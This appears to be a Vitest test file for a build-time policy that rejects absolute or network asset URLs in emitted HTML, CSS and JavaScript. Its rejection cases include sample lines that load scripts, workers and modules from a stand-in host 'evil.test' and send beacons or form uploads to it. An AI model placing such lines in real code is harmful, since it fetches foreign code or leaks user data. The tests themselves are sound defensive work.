import { describe, expect, it } from 'vitest';

import { assertAssetURLs } from './asset-url-policy.mjs';

describe('production asset URL policy', () => {
	it.each([
		['entry.html', '<script src="data:text/javascript,alert(1)"></script>'],
		['entry.html', '<script src="blob:unsafe"></script>'],
		['index.html', '<script src="/evil.js"></script>'],
		['index.html', '<link href="//evil.test/style.css">'],
		['index.html', '<form action=https://evil.test/upload>'],
		['index.html', '<img srcset="./safe.png 1x, /evil.png 2x">'],
		['app.css', 'body { background: url(/evil.png) }'],
		['app.css', '@import "https://evil.test/style.css";'],
		['app.js', "new URL('/asset.js', import.meta.url)"],
		['app.js', "new URL('./asset.js', 'https://evil.test/')"],
		['app.js', "new Worker('https://evil.test/worker.js')"],
		['app.js', "new Worker('data:text/javascript,postMessage(1)')"],
		['app.js', "new Worker('blob:unsafe')"],
		['app.js', "new SharedWorker('//evil.test/worker.js')"],
		['app.js', "new WebSocket('wss://evil.test/socket')"],
		['app.js', "new EventSource('/events')"],
		['app.js', "const request = new XMLHttpRequest(); request.open('GET', '/data')"],
		['app.js', "navigator.sendBeacon('//evil.test/telemetry', body)"],
		['app.js', "importScripts('https://evil.test/worker.js')"],
		['app.js', "self.importScripts('./safe.js', '/evil.js')"],
		['app.js', "fetch('//evil.test/data')"],
		['app.js', "window.fetch('/data')"],
		['app.js', "import('/absolute.js')"],
		['app.js', "import value from 'http://evil.test/module.js'"],
		['app.js', "export { value } from '/absolute.js'"]
	])('rejects %s loader input %#', (path, source) => {
		expect(() => assertAssetURLs(path, source)).toThrow(/Absolute or network URL/);
	});

	it('accepts relative emitted assets without scanning unrelated custom strings', () => {
		expect(() =>
			assertAssetURLs(
				'app.js',
				"const documentation = 'https://example.test'; new URL('../workers/worker.js', import.meta.url); fetch('./data.json')"
			)
		).not.toThrow();
		expect(() =>
			assertAssetURLs(
				'app.js',
				"new WebSocket('./socket'); new EventSource('../events'); navigator.sendBeacon('./metrics', body); importScripts('./worker.js')"
			)
		).not.toThrow();
		expect(() =>
			assertAssetURLs(
				'app.css',
				"@import './theme.css'; body { background: url('../images/background.png') }"
			)
		).not.toThrow();
		expect(() =>
			assertAssetURLs(
				'index.html',
				'<script src="./app.js"></script><form action=./submit><img srcset="./one.png 1x, ../two.png 2x">'
			)
		).not.toThrow();
	});
});
